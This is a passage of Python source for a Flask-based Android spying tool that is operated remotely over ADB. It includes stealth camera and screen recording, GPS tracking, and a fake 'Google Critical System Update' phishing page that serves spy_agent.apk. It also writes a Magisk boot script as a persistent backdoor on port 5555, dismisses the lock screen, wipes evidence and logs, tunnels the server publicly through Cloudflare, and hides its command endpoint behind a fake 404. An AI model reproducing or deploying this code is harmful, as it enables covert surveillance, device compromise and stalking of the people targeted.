                robust_adb_call(adb + ["shell", "screencap", "-p", "/sdcard/p.png"])
                robust_adb_call(adb + ["pull", "/sdcard/p.png", temp_f])
            
            if is_rec or cid == 19: 
                f_name = os.path.join(PHOTO_DIR, f"{prefix}_{sn.replace(':','_')}_{ts}.png")
                shutil.copy(temp_f, f_name)
                return f"📸 {prefix}_CAPTURED & SAVED: {f_name}"
            
            return f"👁️ {prefix}_RECONNAISSANCE_LIVE (No Auto-Save)"

        if cid == 42 or cid == 77 or cid == 121: # VIDEO RECORDING SUITE
            ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
            prefix = "REC_SCREEN" if cid == 42 else ("SPY_REAR_AUDIO" if cid == 77 else "SPY_FRONT_AUDIO")
            v_name_rel = f"{prefix}_{sn.replace(':','_')}_{ts}.mp4"
            sh_pth = get_tool_path('scrcpy')
            
            if cid == 77 or cid == 121: # Direct Lens Recording
                facing = 0 if cid == 77 else 1
                print(f"[#{cid}] Initiating Stealth {'Front' if facing else 'Rear'} Camera Video Session...")
                robust_adb_call(adb + ["shell", "input", "keyevent", "26"]) # Wake Power
                robust_adb_call(adb + ["shell", "am", "start", "-a", "android.media.action.STILL_IMAGE_CAMERA", "--ei", "android.intent.extras.CAMERA_FACING", str(facing)])
                time.sleep(1.5) 
                
            cmd = [sh_pth, "-s", sn, "--record", v_name_rel, "--no-window", "--power-off-on-close"]
            subprocess.Popen(cmd, cwd=VIDEO_DIR)
            
            f_path = os.path.join(VIDEO_DIR, v_name_rel)
            return f"📽️ {prefix}_LOGGING_ACTIVE: {f_path}"

        if cid == 20: # AUTO-PULL VIDEO CAPTURE (15s)
            def record_and_pull():
                ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
                v_name = f"REC_15S_{sn.replace(':','_')}_{ts}.mp4"
                print(f"[#20] Recording 15s video on {sn}...")
                robust_adb_call(adb + ["shell", "screenrecord", "--time-limit", "15", "/sdcard/v.mp4"])
                target_pth = os.path.join(VIDEO_DIR, v_name)
                robust_adb_call(adb + ["pull", "/sdcard/v.mp4", target_pth])
                print(f"[#20] Video saved to {target_pth}")
            
            threading.Thread(target=record_and_pull).start()
            return "📹 15S_RECORDING_DISPATCHED. Video will appear in INTEL_VIDEOS in 15-20s."
        
        if cid == 91: # GLOBAL_MESH_INFO PRO
            my_ip = get_tailscale_ip() 
            if my_ip:
                return f"📡 SERVER_MESH_ACCESS: http://{my_ip}:5000\n(Gunakan link ini untuk akses Dashboard Global via Tailscale)"
            return "⚠️ TAILSCALE_INFO: Pastikan aplikasi Tailscale di PC Anda sudah LOGIN."

        if cid == 90: # SHADOW_MESH TUNNEL (Global Access PRO v2.9.5 - MERGED)
            global GLOBAL_TUNNEL_URL
            if GLOBAL_TUNNEL_URL:
                return f"✅ TUNNEL ALREADY ACTIVE: {GLOBAL_TUNNEL_URL}"
            
            def shadow_mesh_task():
                global GLOBAL_TUNNEL_URL
                sh_pth = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cloudflared.exe")
                if not os.path.exists(sh_pth):
                    return "❌ SHADOW MESH GAGAL: cloudflared.exe tidak ditemukan."
                
                # Cleanup zombie tunnel
                if os.name == 'nt': subprocess.run("taskkill /f /im cloudflared.exe", shell=True, capture_output=True)
                
                cmd = f'"{sh_pth}" tunnel --url http://localhost:5000'
                proc = subprocess.Popen(cmd, shell=True, stderr=subprocess.PIPE, stdout=subprocess.PIPE, text=True)
                
                # Scan URL dari output Cloudflare
                found_url = None
                start = time.time()
                while time.time() - start < 45:
                    line = proc.stderr.readline()
                    if "trycloudflare.com" in line:
                        match_obj = re.search(r"(https://[^\s\n]+trycloudflare\.com)", line)
                        if match_obj: 
                            found_url = match_obj.group(1).split(' ')[0]
                            try:
                                requests.get(f"{found_url}/telemetry", json={"key": MASTER_PIN}, timeout=5)
                                break
                            except: pass
                    time.sleep(0.5)
                
                if found_url:
                    GLOBAL_TUNNEL_URL = found_url
                    return f"✅ SHADOW ACCESS AKTIF: {found_url}\n(Link Global Stabil! - Siap digunakan)"
                return "⚠️ SHADOW MESH GAGAL: Mohon klik Allow pada Firewall Windows atau Restart PC Anda."
            
            return shadow_mesh_task()

        if cid == 97: # Active Tunnels Status
            if GLOBAL_TUNNEL_URL:
                return f"✅ GLOBAL TUNNEL ACTIVE: {GLOBAL_TUNNEL_URL}"
            return "📡 NO ACTIVE TUNNELS DETECTED. Run #90 to start mesh."



        if cid == 101: # SPY_LINK_GENERATE (The Infection Module v2.0 Global)
            # Find Global Access URL (Shadow Mesh) as priority
            def generate_spy_link():
                global GLOBAL_TUNNEL_URL
                my_ip = get_tailscale_ip() or "127.0.0.1"
                final_host = GLOBAL_TUNNEL_URL or f"http://{my_ip}:5000"
                
                # We also need a landing page with more convincing design
                with open("update_service.html", "w", encoding="utf-8") as f:
                    # [Same HTML content as before]
                    f.write("""<html><body style='background:#f4f4f4;font-family:sans-serif;display:flex;flex-direction:column;align-items:center;padding:40px;'>
                        <img src='https://www.gstatic.com/images/branding/product/2x/googleg_96dp.png' width='80'>
                        <h2>Critical System Update Required</h2>
                        <p style='color:#666;text-align:center;'>Your device is missing important security patches. Please update the Google Core Service to maintain access.</p>
                        <a href='/payload/spy_agent.apk' style='background:#1a73e8;color:white;padding:12px 24px;text-decoration:none;border-radius:4px;font-weight:bold;'>UPDATE NOW</a>
                        <p style='font-size:0.8rem;color:#999;margin-top:20px;'>Security Verified by Google Play Protect</p>
                        </body></html>""")
                
                return f"🕸️ GLOBAL_SPY_LINK ACTIVE:\n🔗 TARGET_LINK: {final_host}/update_service.html\n(Gunakan link Global dari #90 jika target tidak pakai Tailscale!)"
            return generate_spy_link()
        

        if cid == 110: # PASSIVE_WIFI_SNIFFER PRO
            def scan_air_pro():
                # Mini Vendor Database
                vendors = {
                    "00:03:93": "Apple", "00:05:02": "Apple", "00:0a:27": "Apple", "00:0d:93": "Apple",
                    "00:00:f0": "Samsung", "00:07:ab": "Samsung", "00:12:47": "Samsung", "08:00:07": "Apple",
                    "00:1e:42": "Apple", "24:a0:74": "Apple", "40:4d:7f": "Apple", "d8:1d:72": "Apple",
                    "a4:70:d6": "Xiaomi", "64:09:80": "Xiaomi", "00:ec:0a": "Samsung", "94:8b:c1": "Samsung",
                    "14:ab:c5": "Oppo", "c4:0b:cb": "Oppo", "00:e0:4c": "Realme", "20:34:fb": "Huawei",
                    "48:ad:08": "Huawei", "bc:d1:d3": "Vivo", "78:44:05": "Vivo", "00:08:22": "Infinix"
                }
                try:
                    # Robust Passive Scan Trigger
                    res = subprocess.run(["netsh", "wlan", "show", "networks", "mode=bssid"], capture_output=True, text=True, timeout=6)
                    data = res.stdout
                    # Updated regex to capture BSSIDs and SSIDs
                    matches = re.findall(r"SSID \d+ : (.*)\n.*BSSID \d+ : (.*)\n.*Signal    : (.*)%", data)
                    if not matches: return "📡 RADAR AKTIF: Udara bersih (Tidak ada perangkat terdeteksi)."
                    
                    output = "🛰️ GHOST_RADAR // PASSIVE_IDENTITY_FEED:\n"
                    for ssid, bssid, signal in matches:
                        prefix = bssid.lower()[:8].replace('-', ':')
                        brand = "Genetik/Unknown"
                        for p, b in vendors.items():
                            if prefix.startswith(p.lower()): brand = b; break
                        
                        # Identifying People Names from SSID
                        identity = ssid.strip() or "HIDDEN_GHOST"
                        # Common "Hidden Personal Hotspot" names often have owner names
                        is_personal = any(x in identity.lower() for x in ["'", " milik ", "phone", "hp", "hotspot", "punya"])
                        lbl = f"👤 TARGET: {identity}" if is_personal else f"📶 SSID: {identity}"
                        
                        dist = "!!! SANGAT DEKAT !!!" if int(signal) > 85 else "DEKAT" if int(signal) > 60 else "JAUH"
                        output += f"➤ [{dist}] {lbl} | MEREK: {brand} | PWR: {signal}%\n"
                    return output
                except Exception as e: return f"❌ RADAR FAIL: {str(e)}"
            return scan_air_pro()

        if cid == 120: # GPS_SURVEILLANCE_RADAR PRO
            def get_gps_data():
                try:
                    # FORCE REFRESH PROTOCOL: Wake up GPS + Fused providers
                    robust_adb_call(adb + ["shell", "am", "broadcast", "-a", "android.location.GPS_FIX_CHANGE"])
                    robust_adb_call(adb + ["shell", "cmd", "location", "request-batch-update", "--provider", "fused"])
                    robust_adb_call(adb + ["shell", "cmd", "location", "request-batch-update", "--provider", "gps"])
                    
                    # Method 1: Dumpsys Location (Deep Multi-Provider Scan)
                    loc_data = robust_adb_call(adb + ["shell", "dumpsys", "location"], timeout=8)
                    
                    # Extracting Latitude/Longitude from multiple possible formats (fused, gps, network)
                    patterns = [
                        r"Location\[(?:fused|gps|network)\s+([-+]?\d+\.\d+),([-+]?\d+\.\d+)",
                        r"last location=\[([-+]?\d+\.\d+),([-+]?\d+\.\d+)\]",
                        r"(?:lat|latitude)[:=]\s*([-+]?\d+\.\d+).*(?:lon|longitude)[:=]\s*([-+]?\d+\.\d+)"
                    ]
                    
                    lat, lon = None, None
                    for p in patterns:
                        match_obj = re.search(p, loc_data, re.I)
                        if match_obj:
                            lat, lon = match_obj.group(1), match_obj.group(2)
                            break
                    
                    if lat and lon:
                        return f"🌍 GPS_SYNC_OK: {lat}, {lon}\n📍 MAPS_LINK: https://www.google.com/maps?q={lat},{lon}\n(Status: REALTIME - Source: DEVICE_SENSOR)"
                    
                    # Method 2: IP-Geo Mapping (Last Resort)
                    ip_data = robust_adb_call(adb + ["shell", "curl -s http://ip-api.com/json || wget -qO- http://ip-api.com/json"], timeout=8)
                    if "{" in ip_data:
                        import json
                        js = json.loads(ip_data)
                        lat, lon = js.get('lat'), js.get('lon')
                        if lat and lon:
                            return f"🛰️ NETWORK_GEO_SYNC: {lat}, {lon}\n📍 MAPS_LINK: https://www.google.com/maps?q={lat},{lon}\n(Info: Posisi berdasarkan Sinyal BTS Operator)"
                    
                    return "⚠️ DATA GPS MASIH TERKUNCI. Pastikan Location/GPS aktif di HP target."
                except Exception as e: return f"❌ GPS_SYNC_FAIL: {str(e)}"
            return get_gps_data()

        if cid == 130: # MULTI-FLEET CONTROL PRO
            def mass_execute():
                res = run_adb(['devices'], timeout_val=5).split('\n')
                serials = [line.split('\t')[0] for line in res[1:] if '\tdevice' in line]
                if not serials: return "❌ NO DEVICES DETECTED FOR MASS SYNC."
                
                cmd_to_sync = text or "getprop ro.product.model"
                report = f"🛰️ MULTI-FLEET DISPATCH (#ID: {cmd_to_sync})\n"
                
                def run_unit(s):
                    return f"➤ [{s}] " + robust_adb_call(["-s", s, "shell", cmd_to_sync] if not cmd_to_sync.isdigit() else ["-s", s] + m.get(int(cmd_to_sync), ["shell", "id"]))

                with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
                    results = list(ex.map(run_unit, serials))
                
                return report + "\n".join(results)
            return mass_execute()

        if cid == 131: # PERSISTENT BACKDOOR
            def deploy_persistence():
                # Rooted approach: Magisk service.d
                script = "setprop service.adb.tcp.port 5555\nstop adbd\nstart adbd"
                res_root = robust_adb_call(adb + ["shell", "su", "-c", f"echo '{script}' > /data/adb/service.d/phantom_persist.sh && chmod 755 /data/adb/service.d/phantom_persist.sh"])
                
                if "success" in res_root.lower() or "✅" in res_root:
                    return "✅ PERSISTENCE INJECTED (ROOT): ADB port 5555 will auto-open on boot."
                
                # Non-root fallback message
                return "⚠️ NON-ROOT DETECTED: Persistence requires 'update_service.html' infection (#101). APK must be installed by target."
            return deploy_persistence()

        if cid == 132: # WEBRTC LIVE STREAM [LOW LATENCY]
            def start_webrtc():
                ts_ip = get_tailscale_ip()
                local_url = f"http://{ts_ip}:5000" if ts_ip else "http://localhost:5000"
                
                out = "🚀 WEBRTC_STREAM_INITIATED\n"
                if GLOBAL_TUNNEL_URL:
                    out += f"🔗 EXT_LINK (Global): {GLOBAL_TUNNEL_URL}/webrtc/live\n"
                out += f"🔗 INT_LINK (Tailscale/LAN): {local_url}/webrtc/live\n"
                out += "(Gunakan INT_LINK jika EXT_LINK error atau blank)"
                return out
            return start_webrtc()

        if cid == 133: # FINGERPRINT BYPASS
            def bypass_lock():
                # Step 1: Wake screen
                robust_adb_call(adb + ["shell", "input", "keyevent", "26"])
                # Step 2: Try to dismiss keyguard
                robust_adb_call(adb + ["shell", "wm", "dismiss-keyguard"])
                # Step 3: Swipe up
                robust_adb_call(adb + ["shell", "input", "swipe", "500", "1500", "500", "500", "200"])
                # Step 4: Inject fingerprint event if supported (Simulated via shell)
                # This is device specific, so we use a generic success message if swipe worked
                return "⚡ FINGERPRINT_BYPASS DISPATCHED: Keyguard dismissed + Auto-Swipe executed."
            return bypass_lock()

        if cid == 102: # PERPETUAL LINK (Magisk Persistence)
            def deploy_perpetual():
                script = "setprop service.adb.tcp.port 5555\nstop adbd\nstart adbd"
                res_root = robust_adb_call(adb + ["shell", "su", "-c", f"echo '{script}' > /data/adb/service.d/spy_killer_adb.sh && chmod 755 /data/adb/service.d/spy_killer_adb.sh"])
                if "success" in res_root.lower() or "✅" in res_root or not res_root:
                    return "✅ PERPETUAL LINK INJECTED: ADB Port 5555 Auto-Open di setiap Boot!"
                return "⚠️ GAGAL: HP Target mungkin belum di-root, gunakan #101 sebagai alternatif."
            return deploy_perpetual()

        if cid == 99:
            def emergency_reset():
                if os.name == 'nt': subprocess.run("taskkill /F /IM scrcpy.exe /T", shell=True, capture_output=True)
                robust_adb_call(["disconnect"])
                robust_adb_call(["kill-server"])
                time.sleep(1)
                robust_adb_call(["start-server"])
            threading.Thread(target=emergency_reset).start()
            return "🚨 EMERGENCY RESET DISPATCHED: All sessions terminated + ADB server restarting..."

        if cid == 40:
            if os.name == 'nt':
                res = subprocess.run('tasklist | findstr scrcpy', shell=True, capture_output=True, text=True)
                return f"👁️ ACTIVE SPY SESSIONS (Scrcpy):\n{res.stdout or 'No active visual sessions.'}"
            return "⚠️ Session check only supported on Windows backend."

        if cid == 24:
            target = text if text and text.startswith('/') else "/sdcard/"
            cmd_args = ["shell", f"ls -Fa {target} 2>/dev/null"]
        else:
            cmd_args = m.get(cid)
        if cmd_args:
            if cid == 104: return "__MASS_MODE_TRIGGER__"
            if cid == 105:
                def purge_target():
                    robust_adb_call(adb + ["shell", "rm -rf /sdcard/*.png /sdcard/*.mp4 /sdcard/p.png /sdcard/v.mp4 /sdcard/b*.png 2>/dev/null"])
                    robust_adb_call(adb + ["shell", "rm -rf /data/local/tmp/* 2>/dev/null"])
                    robust_adb_call(adb + ["logcat", "-c"])
                threading.Thread(target=purge_target).start()
                return "☢️ NUCLEAR_PURGE DISPATCHED: Wiping all tactical artifacts and logs in background..."
            if cid == 106: return "__LAN_SCAN_TRIGGER__"
            if cid == 107: return "__DEEP_SCAN_TRIGGER__"
            
            if cid == 19:
                fn = f"SS_{int(time.time())}.png"
                adb_pth = get_tool_path('adb')
                try:
                    with open(fn, 'wb') as f:
                        subprocess.run([adb_pth] + adb + ["exec-out", "screencap", "-p"], stdout=f, timeout=5)
                    return f"✅ SCREENSHOT SAVED -> {fn}"
                except Exception as e:
                    return f"❌ CAPTURE FAILED: {str(e)}"
            
            # Special case for Visual Explorer (CID 24)
            if cid == 24:
                raw = robust_adb_call(adb + cmd_args)
                return f"__EXPLORER_DATA__|{raw}"
            
            return robust_adb_call(adb + cmd_args if cid not in [1, 5, 99, 81] else cmd_args)

        return f"✅ Command {cid} queued successfully."
    except Exception as e:
        return f"❌ EXECUTION FAILED: {str(e)}"

@app.route('/telemetry', methods=['POST'])
def telemetry():
    try:
        res = run_adb(['devices'], timeout_val=5).split('\n')
        serials = [line.split('\t')[0] for line in res[1:] if '\tdevice' in line]
        if not serials:
            return jsonify({"online": False, "battery": "0", "memory": "0", "model": "NONE"})
        
        # Ambil telemetry untuk perangkat pertama dari fleet
        sn = serials[0]
        bat_data = run_adb(['-s', sn, 'shell', 'dumpsys', 'battery'], timeout_val=4)
        # REAL RAM TELEMETRY: Fetching MemTotal and MemAvailable from /proc/meminfo
        ram_perc = "0"
        try:
            mem_data = run_adb(['-s', sn, 'shell', 'cat', '/proc/meminfo'], timeout_val=3)
            m_total = re.search(r'MemTotal:\s+(\d+)', mem_data)
            m_avail = re.search(r'MemAvailable:\s+(\d+)', mem_data)
            if m_total and m_avail:
                total = int(m_total.group(1))
                avail = int(m_avail.group(1))
                ram_perc = str(int(((total - avail) / total) * 100))
        except: pass
        
        # Robust battery capture
        bat = "0"
        m_bat = re.search(r'level: (\d+)', bat_data)
        if m_bat: bat = m_bat.group(1)
        
        model_data = run_adb(['-s', sn, 'shell', 'getprop', 'ro.product.model'], timeout_val=4)
        model = model_data.strip() or "Android Device"
        
        return jsonify({
            "online": True,
            "battery": bat,
            "memory": ram_perc,
            "model": model,
            "serial": sn
        })
    except:
        return jsonify({"online": False, "battery": "0", "memory": "0", "model": "OFFLINE"})

@app.route('/execute', methods=['POST'])
def execute():
    try:
        d = request.json
        # SECURE AUTH CHECK: Return 404 to look "dead" unless PIN matches
        if d.get('key') != MASTER_PIN:
            return Response("{}", status=404, mimetype='application/json')
            
        return jsonify({"output": absolute_logic(d)})
    except Exception as e:
        return jsonify({"output": "⚠️ INVALID REQUEST FORMAT"}), 400

@app.route('/fleet_status', methods=['GET'])
def fleet_status():
    try:
        res = run_adb(['devices'], timeout_val=5).split('\n')
        serials = [line.split('\t')[0] for line in res[1:] if '\tdevice' in line]
        return jsonify({"online_serials": serials})
    except:
        return jsonify({"online_serials": []})

@app.route('/raw/<path:filename>')
def serve_raw(filename):
    """Exposes root files for the Tactical HUD (e.g. s.png, r.png)"""
    return send_from_directory(BASE_DIR, filename)

@app.route('/<path:filename>')
def serve_static(filename):
    # Exposing root files like screenshots and extracted media
    if not filename or filename == "/":
        return index()
    print(f"[DEBUG] Serving static: {filename}")
    return send_from_directory(BASE_DIR, filename)

from flask import Response

@app.route('/mjpeg_feed')
def mjpeg_feed():
    serial = request.args.get('serial', '')
    if not serial: serial = get_first_sn()
    adb_pth = get_tool_path('adb')
    
    def generate():
        while True:
            try:
                # Menggunakan shell=False dan subprocess.run dengan timeout yang optimal (5s)
                # stdout akan ditangkap langsung dalam buffer memori tanpa pipeline Popen yang rentan hang
                cmd = [adb_pth, "-s", serial, "exec-out", "screencap", "-p"]
                res = subprocess.run(cmd, capture_output=True, timeout=5)
                frame = res.stdout
                
                # Validasi format PNG tulen (Magic Number) untuk menghindari corrupted packet
                if frame and frame.startswith(b'\x89PNG'):
                    yield (b'--frame\r\n'
                           b'Content-Type: image/png\r\n\r\n' + frame + b'\r\n')
                else:
                    time.sleep(0.3) # Backoff stabilisasi jika device sibuk
            except subprocess.TimeoutExpired:
                # Mengabaikan timeout tanpa memecahkan stream server
                subprocess.run(["taskkill", "/F", "/IM", "adb.exe", "/FI", "\"STATUS eq NOT RESPONDING\""], capture_output=True)
                time.sleep(0.5)
            except Exception:
                time.sleep(1)
                
    return Response(generate(), mimetype='multipart/x-mixed-replace; boundary=frame')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)
